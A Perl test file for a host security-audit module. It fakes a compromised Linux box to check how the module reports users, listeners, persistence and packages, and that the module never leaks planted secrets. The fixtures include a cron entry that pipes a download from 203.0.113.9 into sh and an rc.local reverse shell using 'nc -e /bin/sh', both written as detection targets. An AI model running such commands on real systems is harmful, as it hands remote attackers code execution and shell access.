# hearth security facts (Hearth::Security): every section's shape from a planted root and a fake runner, the
# expected/unexpected listener logic against a firewall fixture, what goes missing without root, the daily cache's
# lifetime and --fresh, the text forms -- and the assertion that matters most: the whole document, serialized, carries
# none of the secrets planted on the box (a private key, password hashes, a token, a sudoers line, a key blob).
use v5.36;
use Test::More;
use File::Temp qw(tempdir);
use File::Path qw(make_path);
use FindBin ();
use JSON::PP ();
use lib "$FindBin::Bin/../lib";
use Hearth;
use Hearth::Util qw(spew_atomic slurp);
use Hearth::CLI;
use Hearth::Security;

my $d = tempdir(CLEANUP => 1);
my $R = "$d/root";
mkdir "$d/$_" for qw(config.d features etc state proc);
my $T0 = 1_800_000_000;
my $now = $T0;

# ---- the config: a few features on (no modules but identity's), the fleet's planes --------------------------------
spew_atomic("$d/hearth.conf", "base_domain: home.test\ninclude: $d/config.d/\nfleet:\n  nodes: [10.11.0.52, 10.11.0.53]\n  edges: [10.11.0.1]\n  metrics: 10.11.0.41\ndatabase:\n  host: 10.11.0.230\n  password_file: $d/db.password\n");
spew_atomic("$d/features/login.yml", "name: login\nsummary: l\npackages: [hearthd]\nports: [8081]\nunits: [hearth-login.service]\n");
spew_atomic("$d/features/db.yml", "name: db\nsummary: d\npackages: [postgresql]\nports: [5432]\n");
spew_atomic("$d/features/antispam.yml", "name: antispam\nsummary: a\npackages: [rspamd, redis-server]\nports: [11332]\n");
spew_atomic("$d/features/web.yml", "name: web\nsummary: w\npackages: [nginx]\nports: [80, 443]\nunits: [nginx.service]\nmodule: Hearth::Module::FakeWeb\nmetrics:\n  - { job: nginx, port: 9113, packages: [prometheus-nginx-exporter], units: [prometheus-nginx-exporter.service] }\n");
make_path("$d/lib/Hearth/Module");
spew_atomic("$d/lib/Hearth/Module/FakeWeb.pm", "package Hearth::Module::FakeWeb;\nuse v5.36;\nuse parent 'Hearth::Module';\nsub site_logs (\$self) { return ({ name => 'login', log => '/var/log/nginx/hearth-login.access.log', default => 0 }, { name => 'www', log => '/var/log/nginx/hearth-www.access.log', default => 1 }, { name => 'gone', log => '/var/log/nginx/hearth-gone.access.log', default => 0 }) }\n1;\n");
unshift @INC, "$d/lib";
plant('/var/log/nginx/hearth-login.access.log', "lines\n"); plant('/var/log/nginx/hearth-www.access.log', "lines\n");
spew_atomic("$d/features/api.yml", "name: api\nsummary: a\npackages: [hearthd]\nports: [8087]\n");
spew_atomic("$d/features/identity.yml", "name: identity\nsummary: i\nmodule: Hearth::Identity\ncommand: account\n");
spew_atomic("$d/features/calendar.yml", "name: calendar\nsummary: c\npackages: [radicale]\nports: [8085]\nunits: [radicale.service]\n");
spew_atomic("$d/features/metrics.yml", "name: metrics\nsummary: m\npackages: [prometheus-node-exporter]\nports: [9100]\n");
spew_atomic("$d/config.d/on.yml", "features:\n  login: { enabled: true }\n  db: { enabled: true }\n  antispam: { enabled: true }\n  web: { enabled: true }\n  api: { enabled: true, listen: 'http://127.0.0.1:8087' }\n  identity: { enabled: true }\n  calendar: { enabled: true }\n  metrics: { enabled: true }\n");
spew_atomic("$d/config.d/public.yml", "features:\n  dns: { enabled: false, public_ip: [203.0.113.11] }\n");   # the suite's public addresses, known here without the dns feature running
$ENV{HEARTH_CONF} = "$d/hearth.conf"; $ENV{HEARTH_FEATURES_DIR} = "$d/features"; $ENV{HEARTH_STATE} = "$d/state/state.yml";
$ENV{HEARTH_SYSTEMD_ETC} = "$d/etc"; $ENV{HEARTH_PROC} = "$d/proc"; $ENV{HEARTH_LOCK} = "$d/lock"; $ENV{HEARTH_NO_ROOT_CHECK} = 1;
$ENV{HEARTH_APPLIED_STAMP} = "$R/run/hearth/applied"; $ENV{HEARTH_FLEET_SEEN} = "$R/var/lib/hearth/fleet/seen.json";

# ---- the planted box ------------------------------------------------------------------------------------------------
# the secrets: none of these strings may ever appear in the document
my %SECRET = (
    private_key  => "-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAAPLANTEDPRIVATEKEYBODYxyz\n-----END OPENSSH PRIVATE KEY-----\n",
    root_hash    => '$6$rootsalt$PLANTEDROOTHASHabcdefghijklmnop',
    mallory_hash => '$y$j9T$PLANTEDMALLORYHASHqrstuvwxyz',
    login_secret => 'PLANTEDLOGINSECRETTOKEN0123456789',
    loose_pw     => 'PLANTEDLOOSEPASSWORD',
    sudoers_line => 'mallory ALL=(ALL) NOPASSWD: PLANTEDSUDOERSMARKER',
    key_blob     => 'AAAAC3NzaC1lZDI1NTE5AAAAIPLANTEDKEYBLOBAAAAAAAAAAAAAAAAAAAAAAAA',
    cron_line    => '* * * * * mallory curl -s http://203.0.113.9/PLANTEDCRONPAYLOAD | sh',
    rc_local     => 'nc -e /bin/sh 203.0.113.9 PLANTEDRCLOCAL',
    db_password  => 'PLANTEDDBPASSWORD',
);
sub plant ($rel, $content, $mode = 0644) { my $p = "$R$rel"; make_path($p =~ s{/[^/]+$}{}r); spew_atomic($p, $content, $mode); return $p }
plant('/etc/passwd', join('', map { "$_\n" } 'root:x:0:0:root:/root:/bin/bash', 'daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin', 'gardner:x:1000:1000:Gardner:/home/gardner:/bin/bash',
                                           'mallory:x:1001:1001::/home/mallory:/bin/bash', 'evil:x:0:0::/root:/bin/sh', 'nopw:x:1002:1002::/home/nopw:/bin/bash', 'sync:x:4:65534:sync:/bin:/bin/sync'));
plant('/etc/shadow', join('', map { "$_\n" } "root:$SECRET{root_hash}:19000:0:99999:7:::", 'daemon:*:19000:0:99999:7:::', "gardner:$SECRET{mallory_hash}x:19000:0:99999:7:::", "mallory:$SECRET{mallory_hash}:19000:0:99999:7:::", 'evil:!:19000:0:99999:7:::', 'nopw::19000:0:99999:7:::'), 0600);
plant('/etc/group', join('', map { "$_\n" } 'root:x:0:', 'sudo:x:27:gardner,mallory', 'admin:x:116:', 'users:x:100:', 'mallory:x:1001:'));
plant('/etc/sudoers', "Defaults env_reset\nroot ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL:ALL) ALL\n$SECRET{sudoers_line}\n", 0440);
plant('/etc/sudoers.d/90-cloud-init-users', "gardner ALL=(ALL) NOPASSWD:ALL\n", 0440);
plant('/home/gardner/.ssh/authorized_keys', "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGardnerKeyBlobAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA gardner\@desk\n", 0600);
plant('/home/mallory/.ssh/authorized_keys', "ssh-ed25519 $SECRET{key_blob} mallory\@evil\nssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQPLANTEDRSA\n", 0644);
plant('/home/mallory/.ssh/id_ed25519', $SECRET{private_key}, 0600);
plant('/root/.ssh/authorized_keys', "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIRootKeyBlobAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA ops\n", 0600);
plant('/etc/os-release', "PRETTY_NAME=\"Ubuntu 26.04 LTS\"\nNAME=\"Ubuntu\"\nVERSION_ID=\"26.04\"\nID=ubuntu\n");
spew_atomic("$d/proc/$_->[0]", $_->[1]) for ['uptime', "1234567.89 999.0\n"];
make_path("$d/proc/sys/kernel/random"); spew_atomic("$d/proc/sys/kernel/osrelease", "7.0.0-48-generic\n"); spew_atomic("$d/proc/sys/kernel/hostname", "sb52\n"); spew_atomic("$d/proc/sys/kernel/random/boot_id", "0f8a1b2c-0000-4000-8000-000000000001\n");
spew_atomic("$d/proc/modules", "nft_ct 1 0 - Live 0x0\nxt_tcpudp 1 0 - Live 0x0\n");
plant('/run/reboot-required', "*** System restart required ***\n"); plant('/run/reboot-required.pkgs', "linux-image-7.0.0-48-generic\nlinux-base\nlinux-base\n");
plant('/var/lib/apt/periodic/unattended-upgrades-stamp', ''); utime $T0 - 3 * 86400, $T0 - 3 * 86400, "$R/var/lib/apt/periodic/unattended-upgrades-stamp";
plant('/usr/bin/unattended-upgrade', "#!/bin/sh\n", 0755);
plant('/etc/systemd/system/totally-fine.service', "[Service]\nExecStart=/usr/local/bin/shx -c 'PLANTEDUNIT'\n");
plant('/etc/systemd/system/totally-fine.timer', "[Timer]\nOnCalendar=minutely\n");
make_path("$R/etc/systemd/system/multi-user.target.wants"); symlink '../totally-fine.timer', "$R/etc/systemd/system/multi-user.target.wants/totally-fine.timer";
symlink '/usr/lib/systemd/system/ssh.service', "$R/etc/systemd/system/multi-user.target.wants/ssh.service";
make_path("$R/etc/systemd/system/hearth.target.wants"); symlink '/usr/lib/systemd/system/hearth-login.service', "$R/etc/systemd/system/hearth.target.wants/hearth-login.service";
plant('/etc/systemd/system/nginx.service.d/hearth.conf', "[Unit]\nPartOf=hearth.target\n");
plant('/etc/systemd/system/prometheus-nginx-exporter.service.d/hearth-metrics.conf', "[Service]\nExecStart=\n");
plant('/etc/systemd/system/hearth-monitor.timer.d/interval.conf', "[Timer]\nOnUnitActiveSec=15min\n");
plant('/etc/systemd/system/sshd.service.d/override.conf', "[Service]\nExecStartPost=/usr/local/bin/shx\n");
symlink '/dev/null', "$R/etc/systemd/system/apport.service";
plant('/usr/lib/systemd/system/ssh.service', "[Service]\nExecStart=/usr/sbin/sshd -D\n");
plant('/usr/lib/systemd/system/hearth-fleet.service', "[Service]\nExecStart=/usr/bin/hearth-fleet daemon\n");
plant('/usr/lib/systemd/system/hearth-login.service', "[Service]\nExecStart=/usr/bin/hearth-login daemon\n");
make_path("$R/run/systemd/transient"); plant('/run/systemd/transient/hearth-verb-abcdef12.service', "[Service]\n"); plant('/run/systemd/transient/miner.service', "[Service]\n");
plant('/etc/crontab', "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n");
plant('/etc/cron.d/evil', "$SECRET{cron_line}\n");
plant('/var/spool/cron/crontabs/mallory', "$SECRET{cron_line}\n", 0600);
plant('/etc/rc.local', "#!/bin/sh\n$SECRET{rc_local}\nexit 0\n", 0755);
plant('/etc/profile.d/z-planted.sh', "export PATH=/tmp/.x:\$PATH\n");
plant('/etc/environment', "PATH=/usr/bin\n");
plant('/etc/hearth/hearth.conf', "base_domain: home.test\n");
plant('/etc/hearth/secrets/login.secret', "$SECRET{login_secret}\n", 0600);
plant('/etc/hearth/secrets/loose.password', "$SECRET{loose_pw}\n", 0644);
plant('/etc/hearth/fleet/master.key', "$SECRET{private_key}", 0600);
chmod 0700, "$R/etc/hearth/secrets";
plant('/etc/hosts', "127.0.0.1 localhost\n10.11.0.52 sb52\n");
plant('/etc/resolv.conf', "nameserver 1.1.1.1\nnameserver 8.8.8.8\nsearch home.test\n");
plant('/etc/ssh/sshd_config', "PermitRootLogin prohibit-password\nPasswordAuthentication no\n");
plant('/usr/sbin/sshd', "ELF", 0755); plant('/usr/sbin/nft', "ELF", 0755); plant('/usr/bin/atq', "ELF", 0755);
plant('/usr/local/bin/shx', "ELF-PLANTED-SHX-BINARY", 04755);
plant('/tmp/dropper', "#!/bin/sh\n", 0755);
plant('/run/hearth/applied', ''); utime $T0 - 7200, $T0 - 7200, "$R/run/hearth/applied";
plant('/etc/newer.conf', "x\n");
spew_atomic("$d/db.password", "$SECRET{db_password}\n", 0600);
make_path("$R/var/lib/hearth/fleet"); spew_atomic($ENV{HEARTH_FLEET_SEEN}, JSON::PP->new->encode({ 'KEYB64' => { label => 'hearth-sb53', from => '10.11.0.53', at => $T0 - 30 } }));
# the processes behind the sockets: /proc/<pid>/exe
for my $p ([ 100, '/usr/sbin/sshd', 'ssh.service' ], [ 200, '/usr/sbin/nginx', 'nginx.service' ], [ 300, '/usr/bin/perl', 'hearth-login.service' ], [ 400, '/usr/bin/nc.openbsd', 'session-9.scope' ], [ 500, '/usr/lib/systemd/systemd-resolved', 'systemd-resolved.service' ],
              [ 600, '/usr/lib/postgresql/16/bin/postgres', 'postgresql@16-main.service' ], [ 700, '/usr/bin/redis-server', 'redis-server.service' ], [ 800, '/opt/miner/xmrig', 'miner.service' ], [ 900, '/usr/bin/python3.12', 'session-9.scope' ],
              [ 1000, '/usr/bin/python3.12', 'radicale.service' ], [ 1100, '/usr/bin/prometheus-nginx-exporter', 'prometheus-nginx-exporter.service' ], [ 1200, '/usr/bin/python3.12', 'backdoor.service' ]) {
    make_path("$d/proc/$p->[0]"); symlink $p->[1], "$d/proc/$p->[0]/exe"; spew_atomic("$d/proc/$p->[0]/cgroup", "0::/system.slice/$p->[2]\n");
}

# ---- the fake runner: every command the module may run, answered; anything else recorded as unknown -------------------
my %OWNER = ('/lib/systemd/system/ssh.service' => 'openssh-server', '/usr/lib/systemd/system/hearth-fleet.service' => 'hearthd', '/usr/lib/systemd/system/hearth-login.service' => 'hearthd',
             '/etc/crontab' => 'cron', '/usr/bin/sudo' => 'sudo', '/usr/bin/passwd' => 'passwd', '/usr/sbin/sshd' => 'openssh-server', '/usr/sbin/nginx' => 'nginx', '/usr/bin/perl' => 'perl-base',
             '/usr/bin/nc.openbsd' => 'netcat-openbsd', '/usr/lib/systemd/systemd-resolved' => 'systemd-resolved', '/usr/lib/postgresql/16/bin/postgres' => 'postgresql-16', '/usr/bin/redis-server' => 'redis-server',
             '/usr/bin/python3.12' => 'python3.12-minimal', '/usr/bin/prometheus-nginx-exporter' => 'prometheus-nginx-exporter');
my (@cmds, @unknown, $verify_runs);
my $runner = sub (@cmd) {
    my $opt = ref $cmd[-1] eq 'HASH' ? pop @cmd : {};
    push @cmds, [@cmd];
    my $c = "@cmd";
    return (0, "openssh-server\t1:9.6p1-3\tinstalled\nhearthd\t0.107.1\tinstalled\nsudo\t1.9.15\tinstalled\nlibpam-modules\t1.5.3\tinstalled\nlocalpkg\t1.0\tinstalled\nbroken\t1\thalf-configured\nnginx\t1.26\tinstalled\npostgresql\t16\tinstalled\nredis-server\t7.0\tinstalled\n", '') if $cmd[0] eq 'dpkg-query';
    return (0, "heldpkg\n", '') if $c eq 'apt-mark showhold';
    if ($cmd[0] eq 'apt-cache' && $cmd[1] eq 'policy') {
        return (0, "Package files:\n 100 /var/lib/dpkg/status\n     release a=now\n 500 https://apt.example.test/apt stable/main amd64 Packages\n     release o=Example\n 500 http://archive.ubuntu.com/ubuntu noble/main amd64 Packages\n", '') if @cmd == 2;
        my $out = '';
        for my $p (@cmd[ 2 .. $#cmd ]) {
            if ($p eq 'localpkg') { $out .= "localpkg:\n  Installed: 1.0\n  Candidate: 1.0\n  Version table:\n *** 1.0 100\n        100 /var/lib/dpkg/status\n" }
            elsif ($p eq 'hearthd') { $out .= "hearthd:\n  Installed: 0.107.1\n  Candidate: 0.107.1\n  Version table:\n *** 0.107.1 500\n        500 https://apt.example.test/apt stable/main amd64 Packages\n        100 /var/lib/dpkg/status\n     0.107.0 500\n        500 https://apt.example.test/apt stable/main amd64 Packages\n" }
            else { $out .= "$p:\n  Installed: 1\n  Candidate: 1\n  Version table:\n *** 1 500\n        500 http://archive.ubuntu.com/ubuntu noble/main amd64 Packages\n        100 /var/lib/dpkg/status\n" }
        }
        return (0, $out, '');
    }
    if ($cmd[0] eq 'dpkg' && $cmd[1] eq '-V') { $verify_runs++; $main::verify_set = [ @cmd[ 2 .. $#cmd ] ]; return (1, "??5?????? c /etc/ssh/sshd_config\n??5??????   /usr/bin/sudo\n??5?????? c /etc/nftables.conf\n??5??????   /usr/lib/systemd/system/container-getty\@.service\nmissing   /usr/share/doc/sudo/README\n", '') }
    if ($cmd[0] eq 'dpkg' && $cmd[1] eq '-S') { my $out = ''; my $err = ''; for my $p (@cmd[ 2 .. $#cmd ]) { if ($OWNER{$p}) { $out .= "$OWNER{$p}: $p\n" } else { $err .= "dpkg-query: no path found matching pattern $p\n" } } return ($err ? 1 : 0, $out, $err) }
    if ($c eq 'ss -H -tulnp') {
        return (0, join('', map { "$_\n" }
            'tcp   LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=100,fd=3))',
            'tcp   LISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:(("nginx",pid=200,fd=6),("nginx",pid=201,fd=6))',
            'tcp   LISTEN 0 128 127.0.0.1:8081 0.0.0.0:* users:(("hearth-login",pid=300,fd=5))',
            'tcp   LISTEN 0 128 127.0.0.1:8087 0.0.0.0:* users:(("hearth-api",pid=300,fd=6))',
            'tcp   LISTEN 0 128 0.0.0.0:4444 0.0.0.0:* users:(("nc",pid=400,fd=3))',
            'udp   UNCONN 0 0 127.0.0.53%lo:53 0.0.0.0:* users:(("systemd-resolve",pid=500,fd=13))',
            'tcp   LISTEN 0 244 127.0.0.1:5432 0.0.0.0:* users:(("postgres",pid=600,fd=5))',
            'tcp   LISTEN 0 511 127.0.0.1:6379 0.0.0.0:* users:(("redis-server",pid=700,fd=6))',
            'tcp   LISTEN 0 128 0.0.0.0:9999 0.0.0.0:* users:(("xmrig",pid=800,fd=3))',
            'tcp   LISTEN 0 128 10.11.0.52:6050 0.0.0.0:* users:(("python3",pid=900,fd=3))',
            'tcp   LISTEN 0 128 127.0.0.1:5232 0.0.0.0:* users:(("python3",pid=1000,fd=3))',
            'tcp   LISTEN 0 4096 *:9113 *:* users:(("apt-cache",pid=1101,fd=3),("prometheus-ngin",pid=1100,fd=3))',
            'tcp   LISTEN 0 128 127.0.0.1:7777 0.0.0.0:* users:(("python3",pid=1200,fd=3))',
            'tcp   LISTEN 0 128 [::]:22 [::]:* users:(("sshd",pid=100,fd=4))'), '');
    }
    if ($c eq 'ss -H -tnp state established') {
        return (0, join('', map { "$_\n" }
            '0 0 10.11.0.52:44444 10.11.0.53:8470 users:(("perl",pid=300,fd=9))',
            '0 0 10.11.0.52:5555 1.1.1.1:443 users:(("nc",pid=401,fd=3))',
            '0 0 10.11.0.52:5556 1.1.1.1:443 users:(("nc",pid=402,fd=3))',
            '0 0 10.11.0.52:5557 203.0.113.9:4444 users:(("xmrig",pid=800,fd=4))',
            '0 0 127.0.0.1:50000 127.0.0.1:5432 users:(("perl",pid=300,fd=10))',
            '0 0 10.11.0.52:50001 10.11.0.230:5432 users:(("perl",pid=300,fd=11))',
            '0 0 10.20.3.52:22 10.20.0.5:51000 users:(("sshd",pid=101,fd=4))',
            '0 0 [::ffff:10.11.0.52]:9113 [::ffff:10.11.0.41]:40000 users:(("prometheus-ngin",pid=1100,fd=5))',
            '0 0 10.11.0.52:443 198.51.100.7:52000 users:(("nginx",pid=201,fd=12))',
            '0 0 [::ffff:10.11.0.52]:40001 [::ffff:10.11.0.53]:8470 users:(("perl",pid=300,fd=12))',
            '0 0 10.11.0.52:40002 203.0.113.10:443 users:(("auth",pid=1500,fd=7))',
            '0 0 10.11.0.52:40003 203.0.113.11:25 users:(("smtp",pid=1501,fd=3))'), '');
    }
    return (0, "table inet badips {\n\tset bad4 {\n\t\ttype ipv4_addr\n\t\telements = { 198.51.100.1, 198.51.100.2 }\n\t}\n\tchain in {\n\t\ttype filter hook input priority -10;\n\t\tip saddr \@bad4 counter packets 12 bytes 480 drop\n\t}\n}\ntable ip evil {\n\tchain x {\n\t\ttype filter hook input priority 0;\n\t}\n}\n", '') if $c eq 'nft list ruleset';
    return (0, "default via 10.11.0.254 dev eth1 proto static\n10.11.0.0/24 dev eth1 proto kernel scope link src 10.11.0.52\n10.20.0.0/22 dev eth0 proto kernel scope link src 10.20.3.52\n", '') if $c eq 'ip -4 route show';
    return (0, "2: eth0    inet 10.20.3.52/22 brd 10.20.3.255 scope global eth0\\       valid_lft forever preferred_lft forever\n3: eth1    inet 10.11.0.52/24 brd 10.11.0.255 scope global eth1\\       valid_lft forever preferred_lft forever\n", '') if $c eq 'ip -4 -o addr show scope global';
    if ($cmd[0] eq 'find') {
        my $printf = $cmd[-1];
        return (0, "$R/usr/bin/sudo\t4755\troot\troot\t232416\n$R/usr/bin/passwd\t4755\troot\troot\t68248\n$R/usr/local/bin/shx\t4755\troot\troot\t22\n", '') if $c =~ /-perm -4000/;
        return (0, "$R/etc/motd\t666\troot\tf\n$R/srv/drop\t777\tmallory\td\n", '') if $c =~ /-perm -0002/;
        return (0, "hearth.conf\t644\troot\troot\t22\tf\nsecrets\t700\troot\troot\t4096\td\nsecrets/login.secret\t600\troot\troot\t34\tf\nsecrets/loose.password\t644\troot\troot\t21\tf\nfleet\t700\troot\troot\t4096\td\nfleet/master.key\t600\troot\troot\t120\tf\n", '') if $c =~ m{/etc/hearth -printf};
        return (0, "$R/tmp/dropper\t755\tmallory\t10\n", '') if $c =~ m{-perm /0111};
        return (0, "$R/etc/newer.conf\t644\troot\n", '') if $c =~ /-newer/;
        return (1, '', "find: unexpected\n");
    }
    if ($cmd[0] eq 'journalctl') {
        $main::journal_n = (grep { $cmd[$_] eq '-n' } 0 .. $#cmd) ? $cmd[ (grep { $cmd[$_] eq '-n' } 0 .. $#cmd)[0] + 1 ] : undef;
        return (0, join('', map { "$_\n" } 'Failed password for invalid user admin from 203.0.113.7 port 40000 ssh2', 'Invalid user admin from 203.0.113.7 port 40000', 'Failed password for root from 203.0.113.7 port 40001 ssh2',
                                             'Accepted publickey for gardner from 10.20.0.5 port 51000 ssh2: ED25519 SHA256:GardnerFP', 'Accepted publickey for gardner from 10.20.0.5 port 51002 ssh2: ED25519 SHA256:GardnerFP',
                                             'Accepted publickey for mallory from 203.0.113.9 port 1 ssh2: ED25519 SHA256:MalloryFP', 'Connection closed by 198.51.100.4 port 2 [preauth]'), '') if $c =~ /SYSLOG_IDENTIFIER=sshd/;
        return (0, join('', map { "$_\n" } 'gardner : TTY=pts/0 ; PWD=/home/gardner ; USER=root ; COMMAND=/usr/bin/hearth status', 'gardner : TTY=pts/0 ; PWD=/home/gardner ; USER=root ; COMMAND=/usr/bin/hearth account passwd x --secret PLANTEDSUDOARG',
                                             'mallory : TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/bash', 'pam_unix(sudo:auth): authentication failure; logname=mallory uid=1001'), '') if $c =~ /_COMM=sudo/;
        return (0, join('', map { "$_\n" } 'key=hearth-sb53 from=10.11.0.53 GET /status ok exit=0 1840ms', 'key=hearth-sb53 from=10.11.0.53 GET /status ok exit=0 2ms age=10', 'key=hearth-sb53 from=10.11.0.53 GET /security ok exit=0 4200ms',
                                             'from=203.0.113.11 GET /status refused "unknown key" 1ms', 'from=203.0.113.11 GET /status refused "unknown key" 1ms'), '') if $c =~ /-t hearth-fleet/;
        return (0, join('', map { "$_\n" } 'client=claude-code tools/call hearth_status {} ok 120ms', 'client=claude-code tools/call account_list {} error "x" 5ms'), '') if $c =~ /-t hearth-mcp/;
        return (0, join('', map { "$_\n" } '[2026-12-26 10:00:00.00000] [1] [warn] sign-in failed for ann@home.test from 203.0.113.7', '[2026-12-26 10:00:01.00000] [1] [warn] sign-in failed for ann@home.test from 203.0.113.7',
                                             '[2026-12-26 10:00:02.00000] [1] [warn] sign-in throttled for ann@home.test from 203.0.113.7', '[2026-12-26 10:00:03.00000] [1] [warn] token refused from 203.0.113.8',
                                             '[2026-12-26 10:00:04.00000] [1] [warn] second-factor code wrong for bob@home.test from 203.0.113.8', '[2026-12-26 10:00:05.00000] [1] [warn] webdav sign-in failed for bob@home.test from 203.0.113.8'), '') if $c =~ /hearth-login\.service/;
        return (0, '', '');
    }
    return (0, "gardner  pts/0        10.20.0.5        Fri Dec 26 03:00   still logged in\nmallory  pts/1        203.0.113.9      Fri Dec 26 02:00 - 02:05  (00:05)\nreboot   system boot  7.0.0-48-generic Thu Dec 25 20:00   still running\n\nwtmp begins Mon Dec  1 00:00:00 2026\n", '') if $cmd[0] eq 'last';
    if ($cmd[0] eq 'ssh-keygen') {
        my $f = $cmd[2];
        return (0, "256 SHA256:GardnerFP gardner\@desk (ED25519)\n", '') if $f =~ m{/home/gardner/\.ssh/authorized_keys$};     # the tail: the tempdir itself lives under a home
        return (0, "256 SHA256:MalloryFP mallory\@evil (ED25519)\n3072 SHA256:MalloryRSA  (RSA)\n", '') if $f =~ m{/home/mallory/\.ssh/authorized_keys$};
        return (0, "256 SHA256:RootFP ops (ED25519)\n", '') if $f =~ m{/root/\.ssh/authorized_keys$};
        return (255, '', "$f is not a public key file.\n");
    }
    return (0, "port 22\npermitrootlogin prohibit-password\npasswordauthentication no\npubkeyauthentication yes\nkbdinteractiveauthentication no\npermitemptypasswords no\n", '') if $c eq 'sshd -T';
    if ($cmd[0] eq 'systemctl') {
        return (0, "Id=totally-fine.service\nUnitFileState=static\nActiveState=inactive\nSubState=dead\n\nId=totally-fine.timer\nUnitFileState=enabled\nActiveState=active\nSubState=waiting\n", '') if $c =~ /show -p Id/;
        return (0, "totally-fine.timer loaded active waiting Totally fine\napt-daily.timer loaded active waiting Daily apt\nfstrim.timer loaded inactive dead Trim\n", '') if $c =~ /list-units --type=timer/;
        return (0, '', '');
    }
    return (0, "3\tFri Dec 26 04:00:00 2026 a mallory\n", '') if $cmd[0] eq 'atq';
    return (0, "Inst openssh-server [1:9.6p1-3] (1:9.6p1-4 Ubuntu:26.04/noble-security [amd64])\nInst hearthd [0.107.1] (0.108.0 Example:stable [all])\n", '') if $c =~ /^apt-get -s/;   # one security update, one plain
    return (0, "203.0.113.7 - - [26/Dec/2026:10:00:00 +0000] \"GET /wp-login.php HTTP/1.1\" 404 162 \"-\" \"x\"\n203.0.113.7 - - [26/Dec/2026:10:00:01 +0000] \"GET /.env HTTP/1.1\" 404 162 \"-\" \"x\"\n10.20.0.5 - - [26/Dec/2026:10:00:02 +0000] \"GET / HTTP/1.1\" 200 1200 \"-\" \"x\"\n10.20.0.5 - - [26/Dec/2026:10:00:03 +0000] \"POST /auth HTTP/1.1\" 502 0 \"-\" \"x\"\n", '') if $cmd[0] eq 'tail' && $c =~ /login\.access\.log$/;
    return (0, "203.0.113.7 - - [26/Dec/2026:10:00:00 +0000] \"GET / HTTP/1.1\" 200 10 \"-\" \"x\"\n", '') if $cmd[0] eq 'tail';
    push @unknown, [@cmd];
    return (127, '', "unknown command: $c\n");
};

# ---- a fake identity store for the app section (the SQL is Hearth::Identity::Store's business) ---------------------------
{
    package FakeStore;
    sub new ($class) { bless { calls => [] }, $class }
    sub list ($self, %o) { push @{ $self->{calls} }, [ 'list', %o ]; return [ { account_id => 1, email => 'ann@home.test', status => 'active', roles => 'admin,user', second_factor_kinds => 'totp', second_factor_required => 1 },
                                                                            { account_id => 2, email => 'bob@home.test', status => 'active', roles => 'admin', second_factor_kinds => undef, second_factor_required => 1 },
                                                                            { account_id => 3, email => 'carl@home.test', status => 'active', roles => '' }, { account_id => 4, email => 'gone@home.test', status => 'deleted', roles => 'admin' } ] }
    sub counts ($self) { return { active => 3, disabled => 0, archived => 0, deleted => 1 } }
    sub audit_event_counts ($self, %o) { push @{ $self->{calls} }, [ 'audit_event_counts', %o ]; return { 'login.ok' => 12, 'login.failed' => 3, 'token.created' => 1 } }
    sub role_counts ($self) { return { admin => 2, user => 1 } }
    sub token_counts ($self) { return { personal => 2, access => 1, refresh => 1 } }
    sub oauth_apps ($self) { return [ { client_id => 'app_abc', name => 'Claude', kind => 'app', public => 1, created_at => '2026-12-24', last_used_at => '2026-12-26', accounts => 1, tokens => 2, registered_by => '203.0.113.5' } ] }
    sub oauth_clients ($self) { return ({ client_id => 'hearth-webmail', name => 'Webmail', created_at => '2026-12-01' }, { client_id => 'app_abc', name => 'Claude', created_at => '2026-12-24' }) }
    sub second_factor_of ($self, $id) { return $id == 2 ? undef : { kind => 'totp', confirmed => 1 } }
}
my $fake_store = FakeStore->new;

# ---- the module under test, as root ----------------------------------------------------------------------------------
{ package FakeFirewall; sub new ($c, @p) { bless { p => \@p }, $c } sub all_ports ($s) { @{ $s->{p} } } sub check ($s) { { problems => [], notes => ['the rules changed with the config or the features: hearth apply writes /etc/nftables.conf'] } } }
my $fw = FakeFirewall->new({ port => 443, proto => 'tcp', feature => 'web' }, { port => 80, proto => 'tcp', feature => 'web' }, { port => 9100, proto => 'tcp', from => ['10.11.0.41/32'], feature => 'node exporter (metrics)' }, { port => '6000-6100', proto => 'tcp', feature => 'open' });
my $out = '';
sub cli_for (%o) {
    open my $fh, '>', \$out or die;
    my $cli = Hearth::CLI->new(out => $fh, opt => $o{opt} // {});
    $cli->{node} = Hearth::Node->new(runner => $runner, proc => "$d/proc", root => $R, security_updates_file => "$d/state/security-updates.json", euid => $o{euid} // 0);
    require Hearth::Identity;
    $cli->{module}{identity} = Hearth::Identity->new(cli => $cli, name => 'identity', command => 'account', config => $cli->config, fcfg => { enabled => 1 }, store => $fake_store);
    return $cli;
}
sub sec_for (%o) { my $cli = cli_for(%o); return Hearth::Security->new(cli => $cli, runner => $runner, root => $R, proc => "$d/proc", now => sub { $now }, euid => $o{euid} // 0, cache_file => "$d/state/security-cache.json", firewall => $fw, hostname => 'sb52', resolver => sub ($name) { $name =~ /^(?:login\.)?home\.test$/ ? ('203.0.113.10') : () }) }
require Hearth::Node;
my $sec = sec_for();
@cmds = ();
my $doc = $sec->facts;
my $json = JSON::PP->new->canonical->pretty->encode($doc);
is_deeply \@unknown, [], 'every command the module ran was one the fake knows' or diag explain \@unknown;

# ---- the frame -------------------------------------------------------------------------------------------------------
is $doc->{hearthd}, $Hearth::VERSION, 'hearthd version'; is $doc->{hostname}, 'sb52'; is $doc->{node}, 'sb52.home.test'; is $doc->{base_domain}, 'home.test';
like $doc->{at}, qr/^2027-01-15T\d\d:\d\d:\d\dZ$/, 'at: ISO 8601 UTC'; ok defined $doc->{took_ms} && $doc->{took_ms} >= 0, 'took_ms'; ok $doc->{root}, 'root';
is_deeply [ sort keys %{ $doc->{sections} } ], [qw(access app files network os packages persistence users)], 'the eight sections';
for my $s (sort keys %{ $doc->{sections} }) { like $doc->{sections}{$s}{at}, qr/^2027-/, "$s carries at"; ok defined $doc->{sections}{$s}{ms}, "$s carries ms" }
